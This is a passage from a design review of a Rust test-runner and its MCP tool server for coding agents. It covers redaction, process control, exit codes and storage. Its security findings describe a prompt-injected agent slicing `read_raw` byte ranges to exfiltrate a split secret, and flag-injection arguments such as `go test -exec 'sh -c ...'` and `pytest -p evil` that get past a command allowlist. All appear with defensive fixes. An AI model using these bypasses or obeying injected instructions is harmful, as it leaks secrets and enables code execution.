- **Concrete failure scenario:** Injecting `PYTEST_ADDOPTS=-p fasttest_reporter` and appending to `PYTHONPATH` during `verify` mutates pytest hook execution and violates "verify the unmodified suite" (already noted in `r2-neon.md` A-H2). Worse, under Python 3.11+ hardened environments using `PYTHONSAFEPATH=1` or `python -I`/`-E`, `PYTHONPATH` is ignored by Python; pytest then **aborts immediately with exit 4 (`ModuleNotFoundError: No module named 'fasttest_reporter'`)**, so `ADR-017`'s post-run *"If the `hello` record is missing, fall back to JUnit"* never triggers because no JUnit file was ever produced!
- **Concrete fix:** Never load custom reporter plugins during `fasttest verify` (native JUnit/JSON only). Gate `ADR-017` plugins behind opt-in `--plugin`, skip injection when `PYTHONSAFEPATH` / `-I` / `-E` is active, and treat plugin-load failure as an immediate retry without `-p fasttest_reporter` rather than a suite error.

#### L-H8 (High) — MCP security & protocol defects: `read_raw` slice-boundary redaction bypass, unredacted `detail`/`fingerprint_inputs`, detached-run DoS, and missing `verify` / `isError` contract
- **File + section:** `docs/decisions/ADR.md` §ADR-002, §ADR-012; `docs/architecture/CONTRACTS.md` §2, §3; `docs/architecture/ARCHITECTURE.md` §5.
- **Concrete failure scenarios:**
  1. **Byte-window redaction bypass on `read_raw`:** `read_raw` lets an MCP client choose arbitrary `{offset, len}` byte ranges. A prompt-injected agent can slice right across a secret prefix (`ghp_12` in call 1, `34567890abcdef...` in call 2); regex redaction applied only to the returned slice misses the split token and exfiltrates the full secret.
  2. **Unredacted `detail` and `fingerprint_inputs`:** `ADR-012` line 241 applies redaction only to *"the summary and to MCP `read_raw`"*, omitting `get_failures`, `get_failure_detail` (`message`, `snippet`, `fingerprint_inputs`), and `test_history`. Secrets printed in assertion messages leak verbatim via `get_failure_detail`.
  3. **Detached-run fork/resource DoS:** `CONTRACTS.md` §3 allows unlimited detached runs (`run_tests { detach: true }`) that explicitly survive `fasttest mcp` shutdown, with no per-repo concurrency limit and no `cancel_run` tool. A stuck agent loop can spawn dozens of simultaneous `cargo test` / `pytest` trees.
  4. **Missing Unicode BiDi / `\r` sanitization:** `ARCHITECTURE.md` §5 strips ANSI but does not strip/escape Unicode BiDi overrides (`U+202A–U+202E`, `U+2066–U+2069`) or `\r` spoofing characters (Trojan Source / prompt-injection spoofing).
  5. **Protocol omissions:** `CONTRACTS.md` §3 does not specify `isError: false` for domain test failures (exit 1) vs `isError: true` for tool/protocol errors, does not define the race when `notifications/cancelled` arrives while a response is queued on the stdout channel, has no MCP `verify` tool/flag, and emits shell CLI strings (`"fasttest verify"`) inside `next[]` of MCP responses.
- **Concrete fix:**
  1. In `read_raw`, expand the read window by `±512 B` (or to full enclosing line boundaries), redact the expanded buffer, then slice back to `[offset, offset+len]`.
  2. Apply redaction to **all** derived surfaces (`run`, `failures`, `detail` including `snippet` and `fingerprint_inputs`, `history`, `read_raw`) and strip Unicode BiDi + C0/CR controls in `fasttest-core`.
  3. Cap concurrent active test runs per repo (default `1`, configurable) and add `cancel_run { run_id }` for detached runs.
  4. Document `isError: false` for test/build failures, suppress response emission on acknowledged cancellation, add `verify: bool` to `run_tests` (or a `verify` tool), and emit structured or surface-appropriate `next[]` hints.

#### L-H9 (High) — `fasttest-core` purity leaked by env-var redaction and snippet I/O
- **File + section:** `docs/decisions/ADR.md` §ADR-001, §ADR-014; `docs/architecture/ARCHITECTURE.md` §1, §5 ("Redact").
- **Concrete failure scenario:** `ADR-001` declares `fasttest-core` I/O-free, yet `ARCHITECTURE.md` §5 places env-var secret scanning (`std::env::vars()`) inside `fasttest-core`'s redaction stage, and `ADR-014` leaves snippet canonicalization/file-reading unowned. Reading process globals in `fasttest-core` breaks purity and test determinism.
- **Concrete fix:** Pass `&[SecretValue]` (collected once by `[bin] service`) and `SnippetBytes` (read and root-jailed by `[bin] service`) into `fasttest-core` as pure arguments; enforce zero `std::fs`/`std::env` calls in `fasttest-core` via `clippy.toml` `disallowed-methods` (explicitly enumerating each path) or `verify.sh`.

---

### Medium

#### L-M1 (Medium) — `signal-hook` atomic flags do not wake `poll(pidfd)`
- **File + section:** `docs/decisions/ADR.md` §ADR-003, §ADR-004 item 4.
- **Concrete failure scenario:** If `fasttest-exec` blocks in `poll(pidfd, timeout)` while `signal-hook` only flips an `AtomicBool`, `SIGINT`/`SIGTERM` or MCP `notifications/cancelled` will not wake `poll()` until the timeout expires (up to 30 m), violating responsive cancellation.
- **Concrete fix:** Register a `signal-hook` self-pipe (or Linux `signalfd`) and a `CancelToken` wakeup pipe/eventfd in the same `poll()` fd set as `pidfd`.

#### L-M2 (Medium) — `fasttest status` is ambiguous in multi-suite repos and `scope_key` churns on filtered runs
- **File + section:** `docs/decisions/ADR.md` §ADR-007, §ADR-009; `docs/architecture/CONTRACTS.md` §1 (`status`).
- **Concrete failure scenario:** `fasttest status` takes no `--suite` or `--runner` argument. In a repo with both Rust (`cargo`) and TypeScript (`vitest`) suites, a verified `vitest` run can make `fasttest status` exit `0` even though Rust tests failed or never ran. Meanwhile, hashing full `normalized argv` into `scope_key` breaks baseline lookup whenever a user adds `-v` or a filter flag.
- **Concrete fix:** Add `--suite <name>` / `--runner <fw>` to `fasttest status`; when omitted in a multi-suite repo, require all configured `[suites.*]` to be verified at the current `tree_hash` (exiting 7 otherwise). Strip non-semantic verbosity flags and user test filters when computing a suite's `scope_key`.

#### L-M3 (Medium) — `max_raw_bytes = 256MiB` per stream vs `1 GiB` retention evicts history in 2 runs; pinned-over-budget behavior is undefined
- **File + section:** `docs/decisions/ADR.md` §ADR-011; `docs/architecture/CONTRACTS.md` §4 (`[run]`, `[retention]`).
- **Concrete failure scenario:** Two streams × 256 MiB = 512 MiB per run; 2 verbose runs consume the entire 1 GiB retention cap, pruning all prior raw logs despite `max_runs = 100`. If pinned runs (baselines + latest failures across multiple scopes + active leases) exceed 1 GiB, GC behavior is unspecified.
- **Concrete fix:** Lower default `max_raw_bytes` to `64MiB` combined (`32MiB`/stream), define an explicit `retention_pinned_exceeds_budget` warning when pinned runs exceed `max_raw` (never deleting pinned runs silently), and optionally zstd-compress raw logs older than the 10 most recent runs.

#### L-M4 (Medium) — `ADR-015` Pass 1 renders all 10,000 groups at L0, overflowing the 4 KiB budget by ~200x
- **File + section:** `docs/decisions/ADR.md` §ADR-015 ("Filling", step 1 & Golden tests).
- **Concrete failure scenario:** Rendering 10,000 L0 groups (~80 B each) produces ~800 KB before Pass 2 even begins, violating the 4096-byte budget invariant.
- **Concrete fix:** Pass 1 must reserve the mandatory envelope first (enforcing a minimum `--summary-max-bytes >= 1024`) and add L0 groups in rank order **only while** `serde_json::to_vec` stays within `max_bytes`, counting every omitted group in `truncated.groups` and `truncated.tests`.

#### L-M5 (Medium) — `ADR-014` stores 2 KiB snippets for every group at finalization (SQLite bloat) and leaves deleted/shortened files unspecified
- **File + section:** `docs/decisions/ADR.md` §ADR-014; `docs/architecture/CONTRACTS.md` §2, §6 (`groups.snippet_json`).
- **Concrete failure scenario:** A 10,000-group run writes ~20 MiB of source snippets into SQLite per run. If a file is deleted or shortened before `detail` renders, re-hashing the "current region" has no defined behavior.
- **Concrete fix:** Capture snippets at finalization only for the top K groups (e.g. 50) and fetch on-demand for the rest; specify deleted/shortened file as `changed_since_run: true` rendering the stored snippet.

#### L-M6 (Medium) — Exit code 7 on explicit user-narrowed CLI runs (`--affected`, `rerun`, `-k`) breaks standard shell ergonomics (`OPEN.md` U1)
- **File + section:** `docs/decisions/ADR.md` §ADR-008; `docs/decisions/OPEN.md` U1; `docs/architecture/CONTRACTS.md` §1.
- **Concrete failure scenario:** Running `fasttest run -- pytest -k test_login` or `fasttest rerun` exits **7** even when every requested test passes, causing standard CLI scripts, Makefiles, and pre-commit hooks (`&&`) to treat passing targeted runs as failures.
- **Concrete fix:** Keep `fasttest verify` and `fasttest status` strictly returning 0 iff `verified == true` (exit 7 otherwise). If keeping exit 7 as the default for `run --affected` / `rerun` / `filtered`, add an explicit `--allow-unverified` CLI flag (returning 0 while keeping `verified: false` in JSON) so human workflows are not broken.

#### L-M7 (Medium) — `ADR-016` external `LineSelector`/`RankHint` sidecars lack IPC contract, timeout, and untrusted-repo config ban
- **File + section:** `docs/decisions/ADR.md` §ADR-016; `docs/architecture/ARCHITECTURE.md` §10.
- **Concrete failure scenario:** No wire schema, timeout, or executable-path restriction is defined for `fasttest-trim` or `RankHint`. Allowing `fasttest.toml` to specify a sidecar binary path would create another RCE vector in cloned repos; a hung sidecar would block summary emission.
- **Concrete fix:** Forbid configuring external sidecar paths in repo `fasttest.toml` (CLI flag or user-global config only); enforce a 2 s timeout, bounded output size, strict post-validation (exact set-membership check proving no group was dropped, merged, or relabeled), and fail-open fallback to `Deterministic`.

---

### Low

#### L-L1 (Low) — `tools/list` ≤ 3 KB budget is likely too small for 8 tools with full JSON Schemas
- **File + section:** `docs/decisions/ADR.md` §ADR-012; `docs/architecture/CONTRACTS.md` §3.
- **Concrete failure scenario:** 8 tools with full `inputSchema`s (12-value framework enum, numeric bounds, descriptions, annotations) exceed 3 KB, forcing terse descriptions that degrade agent tool selection.
- **Concrete fix:** Either trim to 6 core tools or measure and set the golden cap to 4–5 KB.

#### L-L2 (Low) — `fasttest-exec` tail reader cannot emit per-test `done`/`failed` counts without violating crate boundaries
- **File + section:** `docs/decisions/ADR.md` §ADR-004 item 8; `docs/architecture/CONTRACTS.md` §2 line 127.
- **Concrete failure scenario:** `CONTRACTS.md` shows `{"done": 120, "failed": 3, "approximate": true}`, but `fasttest-exec` does not know adapters (`ADR-001`) and artifact runners (JUnit/Vitest JSON) don't emit uniform stdout test counts.
- **Concrete fix:** Make `done`/`failed` `Option<u32>` (`null` when unavailable), always emit `stdout_bytes`/`stderr_bytes`/`elapsed_ms`, and keep any optional line-progress parser in `fasttest-core` invoked by `service`.

#### L-L3 (Low) — Missing `error.code -> exit_code` mapping in `CONTRACTS.md` §2
- **File + section:** `docs/architecture/CONTRACTS.md` §1, §2 ("Errors").
- **Concrete failure scenario:** Read-only commands list `raw_pruned`, `run_still_running`, `store_unavailable`, etc., without mapping each to exit code 2, 3, or 6.
- **Concrete fix:** Add a complete `error.code -> exit_code` table to `CONTRACTS.md` §2.

---

## 3. Part B — Critique of Other Reviewer's Proposals (`r1-neon.md` and `r2-neon.md`)

### Blockers

#### B-B1 (Blocker) — `r1-neon.md` §6.2 still merges distinct failures under literal normalization; `r2-neon.md` L-B1's "first two numeric tokens" is fragile
- **File + section:** `docs/research/reviews/r1-neon.md` §0 B6, §2.3, §6.2 rule 3; `docs/research/reviews/r2-neon.md` L-B1.
- **Concrete failure scenario:** `r1-neon.md` §6.2 normalizes all numbers, hex, paths, and quoted strings to `<_>` for grouping, merging `expected 200, got 404` and `expected 200, got 500` into one `Group` and merely tagging `heterogeneous: true` — directly violating Hard Constraint #6 (*"Distinct failures must never merge only because their messages look similar"*). `r2-neon.md` L-B1 walks this back to `fp_strict`, **but** proposes extracting *"the first two numeric tokens"* as fallback discriminants, which still merges `"retry 1 on port 54321: HTTP 404"` and `"retry 1 on port 54321: HTTP 500"` (because `1` and `54321` consume both slots!).
- **Concrete fix:** Hash the full VOLATILE-masked message (up to 8 KiB) for `fp_strict` (never a "first two numbers" heuristic), and keep `cluster` purely as a non-merging display hint.

#### B-B2 (Blocker) — `r1-neon.md` §4.2/§4.3 pipe-reader `Drop::join()` deadlocks on escaped grandchildren, and `r2-neon.md` L-B2's `pre_exec` fix still fails `unsafe_code = "forbid"`
- **File + section:** `docs/research/reviews/r1-neon.md` §4.2 items 2–4, §4.3; `docs/research/reviews/r2-neon.md` L-B2.
- **Concrete failure scenario:** `r1-neon.md` §4.3 requires `ProcessGuard::drop` to call `JoinHandle::join()` on pipe reader threads; if a grandchild calls `setsid()` and keeps stdout/stderr open, `join()` hangs forever (which `r2-neon.md` L-B5 later acknowledged). Meanwhile, `r2-neon.md` L-B2 suggests *"Use `rustix::process::set_pdeathsig` (safe wrapper) inside `pre_exec`'s safe body"* to preserve `unsafe_code = "forbid"`. Because `std::os::unix::process::CommandExt::pre_exec` is itself an **`unsafe fn`**, calling it inside a crate with `unsafe_code = "forbid"` **still fails to compile**!
- **Concrete fix:** Do not call `CommandExt::pre_exec` under `forbid`; use `CommandExt::process_group(0)` plus supervisor re-exec (setting `set_parent_process_death_signal(SIGTERM)` + `getppid()` re-check on the supervisor itself), or switch `fasttest-exec` to `deny` with one audited `sys.rs`.

---

### High

#### B-H1 (High) — `r2-neon.md` L-B4 demands bumping `schema_version` to `2` before any v1 code or client exists
- **File + section:** `docs/research/reviews/r2-neon.md` L-B4, §7 item 8.
- **Concrete failure scenario:** `r2-neon.md` flags `schema_version: 1` as a Blocker and requires shipping the very first release at `schema_version: 2` with *"a compatibility note for clients pinned to v1"*, even though zero Rust code, zero binaries, and zero v1 clients exist (`AGENTS.md` line 5). Shipping v1.0 at `schema_version: 2` injects permanent confusion for zero benefit.
- **Concrete fix:** Keep `schema_version: 1` for the initial implementation, reconcile `STANDARDS.md` §5 and `DECISIONS.md` in the same pre-P0 commit, and enforce bumps once P0 contract goldens exist.

#### B-H2 (High) — `r1-neon.md` §9.4 allows arbitrary MCP `command`, and `r2-neon.md` L-B3's `argv[0]` + "flags only" check still permits flag-injection RCE
- **File + section:** `docs/research/reviews/r1-neon.md` §9.4; `docs/research/reviews/r2-neon.md` L-B3, §7 item 5.
- **Concrete failure scenario:** `r1-neon.md` §9.4 passes arbitrary `command` strings over MCP. `r2-neon.md` L-B3 tightens this to an `[mcp] allow_commands` list on `argv[0]` and *"args restricted to flags"* (§7 item 5), which still allows `go test -exec "sh -c ..."`, `cargo test --config 'target.*.runner=...'`, `pytest -p evil`, and `vitest --globalSetup evil.js`.
- **Concrete fix:** Enforce a strict per-adapter **flag allowlist** on MCP `run_tests.args` (see `L-B3`).

#### B-H3 (High) — `r2-neon.md` A-B1's `.git/index`-stat tree-hash cache is unsound and silently skips tests on edited files
- **File + section:** `docs/research/reviews/r2-neon.md` A-B1 ("Fix"), L-H11 ("Fix").
- **Concrete failure scenario:** `r2-neon.md` A-B1 proposes computing `tree_hash` via `git ls-files ... | git hash-object --no-filters --stdin-paths` and *"Cache by index stat to avoid repeat cost."* Two defects: (1) editing tracked or untracked files in the working tree does **not** modify `.git/index`'s mtime or size! Caching `tree_hash` by `.git/index` stat returns the stale hash after code edits, causing `fasttest status` to report a modified tree as `verified: true` and `fasttest run --affected` to compute zero changed files (violating Hard Constraints #1 and #3); (2) `git hash-object --stdin-paths` hashes raw blob bytes without filenames/modes, so renaming or moving a file can keep the same blob sequence, and broken symlinks cause `git hash-object` to error out.
- **Concrete fix:** Hash `(rel_path, mode, symlink_target_or_content_sha256)` directly in Rust over `git ls-files --cached --others --exclude-standard -z`; cache individual file digests only by each file's own `(mtime, ctime, size, inode)`, never by `.git/index` stat alone.

#### B-H4 (High) — Both `r1-neon.md` and `r2-neon.md` miss `igl`, `nextest` doctest skipping, Vitest dual-reporter timeout gap, and `cargo test` cross-stream attribution
- **File + section:** `docs/research/reviews/r1-neon.md` §5.2, §5.3; `docs/research/reviews/r2-neon.md` L-H3, L-H9, §6 C6.
- **Concrete failure scenario:** Neither paper accounts for `igl` (`[V]` native `test-suite-finished` JSON and repo requirement), neither catches `[V]` `nextest` exiting `0` on failing doctests, `r1-neon.md` §5.2 omits `--reporter=default` for Vitest (leaving stdout empty on timeout), and `r2-neon.md` C6 adopts direct-to-file redirects without solving `[V]` `cargo test` stderr/stdout crate attribution.
- **Concrete fix:** Adopt the adapter fixes in `L-B4`, `L-H1`, `L-H2`, and `L-H3`.

---

### Medium & Low

#### B-M1 (Medium) — `r1-neon.md` §7.3 & `r2-neon.md` accept in-repo `.fasttest/` without addressing Docker secret exfiltration or `git clean -fdx`
- **File + section:** `docs/research/reviews/r1-neon.md` §7.3 ("Placement"); `docs/research/reviews/r2-neon.md` §7.
- **Concrete failure scenario:** `r1-neon.md` rejects XDG because *"run artifacts reference repo-relative paths, and worktrees need isolated state"* — both of which are trivially satisfied by XDG keyed on `sha256(realpath(root))` + `workspace.json`, without exposing 1 GiB of unredacted raw logs to `docker build .` or losing history to `git clean -fdx` `[V]`.
- **Concrete fix:** Default to `$XDG_STATE_HOME/fasttest/workspaces/<hash>/` (see `L-H6`).

#### B-M2 (Medium) — `r2-neon.md` L-M8 reintroduces mtime-based snippet staleness (unreliable on checkout/coarse FS)
- **File + section:** `docs/research/reviews/r2-neon.md` L-M8 vs `docs/decisions/OPEN.md` (Rejected alternatives: *"Detecting staleness from mtime"*).
- **Concrete failure scenario:** `r2-neon.md` L-M8 recommends *"Keep `stale` computed from run-end mtime against the file's current mtime"*, which produces false positives/negatives across `git checkout`, `touch`, and sub-second edits on coarse filesystems.
- **Concrete fix:** Use content SHA-256 of the snippet region (`ADR-014`), not mtime.

#### B-M3 (Medium) — Contradictory exit-code numbering across `r1-neon.md` and `r2-neon.md`
- **File + section:** `docs/research/reviews/r1-neon.md` §9.2 (codes 0–8: 6=capture, 7=internal, 8=interrupted); `docs/research/reviews/r2-neon.md` L-B4 (0–6), L-H2 (7=unverified pass, precedence omits 6/7), A-M4 (8=tool error).
- **Concrete failure scenario:** Codes 6, 7, and 8 have three incompatible definitions across the two papers, and `r2-neon.md` L-H2's precedence string `2 > 3 > 4 > 1 > 5 > 0` omits codes 6 and 7.
- **Concrete fix:** Lock a single 0–7 table with a total precedence order over all 8 codes (`2 > 6 > 3 > 4 > 1 > 5 > 7 > 0`).

#### B-M4 (Medium) — `r1-neon.md` §9.4 MCP `resources` templates duplicate tools and widen the security surface
- **File + section:** `docs/research/reviews/r1-neon.md` §9.4 (`fasttest://runs/{run_id}/raw/{stream}`).
- **Concrete failure scenario:** Adding MCP resource templates alongside `read_raw` and `get_failure_detail` duplicates redaction, pagination, and path-confinement logic on a second surface that many coding-agent MCP clients do not support.
- **Concrete fix:** Keep MCP strictly tools-only for MVP (`ADR-002`).

#### B-L1 (Low) — `r2-neon.md` L-M6's 1-hour blanket GC grace window risks `ENOSPC` on a 31 GB-free disk
- **File + section:** `docs/research/reviews/r2-neon.md` L-M6; `docs/research/REVIEW_BRIEF.md` (31 GB free).
- **Concrete failure scenario:** An agent loop running 60 verbose runs in 30 minutes bypasses GC completely under a 1-hour hard grace window, risking disk exhaustion.
- **Concrete fix:** Use short-TTL reader leases (`ADR-011`) + atomic `.trash/` rename instead of a blanket 1-hour delay.

---

## 4. In-Repo `.fasttest/` vs XDG State Directory — Decision Synthesis

| Criterion | In-repo `<root>/.fasttest/` (`ADR-010`) | `$XDG_STATE_HOME/fasttest/workspaces/<hash>/` |
|---|---|---|
| `git status` cleanliness `[V]` | Clean (`''`) via `.fasttest/.gitignore` (`*`) | Always clean; zero repo files |
| `git clean -fdx` survival `[V]` | **FAIL** — `git clean -fdx` deletes `.fasttest/` and all history | **PASS** — completely untouched |
| `docker build .` / `npm pack` / `tar` secret safety | **FAIL** — unredacted logs (up to 1 GiB) leak into Docker build contexts & tarballs unless user edits `.dockerignore` | **PASS** — outside working tree, mode `0700` |
| File watchers (`vitest`, `vite`, `cargo watch`) | **AT RISK** — `state.db-wal` / `stdout` writes inside root can trigger watcher loops | **PASS** — zero inotify traffic inside repo |
| Read-only repos / Nix / mounted containers | Needs a second fallback path (`ADR-010` picks wrong `XDG_CACHE_HOME`) | Single uniform path everywhere |
| Git worktrees | Siloed per worktree (loses flaky history on ephemeral worktrees) | Isolated per `realpath(root)` hash by default, with `git_common_dir` link for optional shared `test_stats` |
| Discoverability / manual deletion | Easy (`rm -rf .fasttest`) | Easy via `fasttest doctor` (prints exact path) and `fasttest gc --all` |

**Recommendation:** Make `$XDG_STATE_HOME/fasttest/workspaces/<sha256(realpath root)[..16]>/` (mode `0700`) the **default**, with `FASTTEST_STATE_DIR` / `--state-dir` override and automatic opt-in to `<root>/.fasttest/` *only* if the user explicitly creates `.fasttest/`. Never fall back to `$XDG_CACHE_HOME` for SQLite history/baselines.

---

## 5. Where the Other Reviewer Was Right and I Was Wrong

Reviewing `r1-neon.md` and `r2-neon.md` against my own Round 1 paper (`r1-agy-neon.md`) and today's live probes, the other reviewer was clearly right — and my R1 proposal was wrong or weaker — on nine concrete points:

| # | Topic | Where Reviewer B was right | My R1 mistake (`r1-agy-neon.md`) | Adoption |
|---|---|---|---|---|
| 1 | **`SIGINT` before `SIGTERM`** | `r2-neon.md` C8 (`ADR-004` item 5) | My §6.2 escalated `SIGTERM` -> 2 s -> `SIGKILL`. Live probe `[V]` proved `SIGTERM` produces **zero** pytest JUnit XML (`xml_exists=False`), whereas `SIGINT` flushes `sig.xml` (`329 B`) with completed tests! | Adopt `SIGINT` (2 s) -> `SIGTERM` (2 s) -> `SIGKILL`, plus nameless `<testcase>` & exit-2 handling. |
| 2 | **Pipe-reader `JoinHandle::join()` hang** | `r2-neon.md` L-B5, C6 (`ADR-004` item 3) | My §6.1/§6.3 proposed a "500 ms post-exit pipe-drain deadline" while calling `join()` in `ProcessGroupGuard::drop`. Rust `JoinHandle::join()` has no timeout, so a `setsid()`-escaped grandchild holding stdout open hangs `Drop` forever. | Use direct-to-file redirects by default (or `O_NONBLOCK` + `poll` with non-joining abandon on timeout for `cargo test` chunk indexing). |
| 3 | **Named suites & no arbitrary MCP `command[]`** | `r2-neon.md` L-B3, C17 (`ADR-012`) | My §11.5 exposed `run_tests { command: string[] }` with an optional prefix allowlist — unsafe by default and verbose on tokens. | Adopt `[suites.<name>]`, ban `wrap` over MCP, and add a strict per-adapter flag allowlist (`L-B3`). |
| 4 | **Detached MCP runs & `get_run_status`** | `r2-neon.md` L-H4, C11 (`ADR-012`) | My §11.4 relied solely on 5 s `notifications/progress`, missing that MCP clients enforce hard 30–60 s tool-call timeouts. | Adopt soft-deadline detach + `get_run_status` long-poll + concurrency cap + `cancel_run`. |
| 5 | **Unverified subset pass must not silently exit 0** | `r1-neon.md` B5, §2.2; `r2-neon.md` L-H2, A-H4 | My §11.2 exited `0` for passing `--affected` and `rerun` runs identically to full runs, risking exit-code-only agents treating partial passes as verified green. | Adopt `RunStatus::derive` pure truth table and explicit non-zero unverified-pass gating (strict on `verify`/`status`; exit 7 or `--allow-unverified` on subset `run`). |
| 6 | **Affected baseline = last verified tree, not `HEAD`** | `r2-neon.md` L-H11, C10 (`ADR-009`) | My §10 diffed against `git diff HEAD`, which silently skips tests whenever an agent commits an unverified change. | Diff against the last verified run's baseline manifest per `scope_key` (computed safely in Rust without `git add -A`). |
| 7 | **Runner retries (`attempt`) & snippet staleness** | `r2-neon.md` L-M5; `r1-neon.md` §6.3 (`ADR-014`) | My §9.2 `test_outcomes` PK `(run_id, test_id)` dropped retry attempts (hiding runner-level flakiness), and my §8.1 snippet reader lacked staleness detection when files changed after a run. | Add `attempt` to `results` PK + `PassedWithFlaky`, and store snippet content SHA-256 (`ADR-014`). |
| 8 | **Structured `warnings` & explicit `raw_pruned` error** | `r2-neon.md` A-H3, C12 (`CONTRACTS.md` §2) | My §5 `ParsedRun.warnings: Vec<String>` risked untrusted runner text leaking into `warnings[]`, and my `detail` returned `raw_excerpt: null` instead of a typed `raw_pruned` error on `read_raw`. | Use structured `{code, ...}` warnings (zero raw runner text) and explicit `error.code = "raw_pruned"`. |
| 9 | **Separating `fasttest-store` from `fasttest-core`** | `r2-neon.md` §6 ("Where the lead is right") (`ADR-001`) | My §4 put `store` (`rusqlite`) inside `fasttest-core`, leaving `distill`/`adapters` purity enforced only by review instead of Cargo. | Adopt the 4-crate split (`core`, `exec`, `store`, `bin`), fixing the `Adapter` trait split (`L-B5`) and env/snippet purity (`L-H9`). |
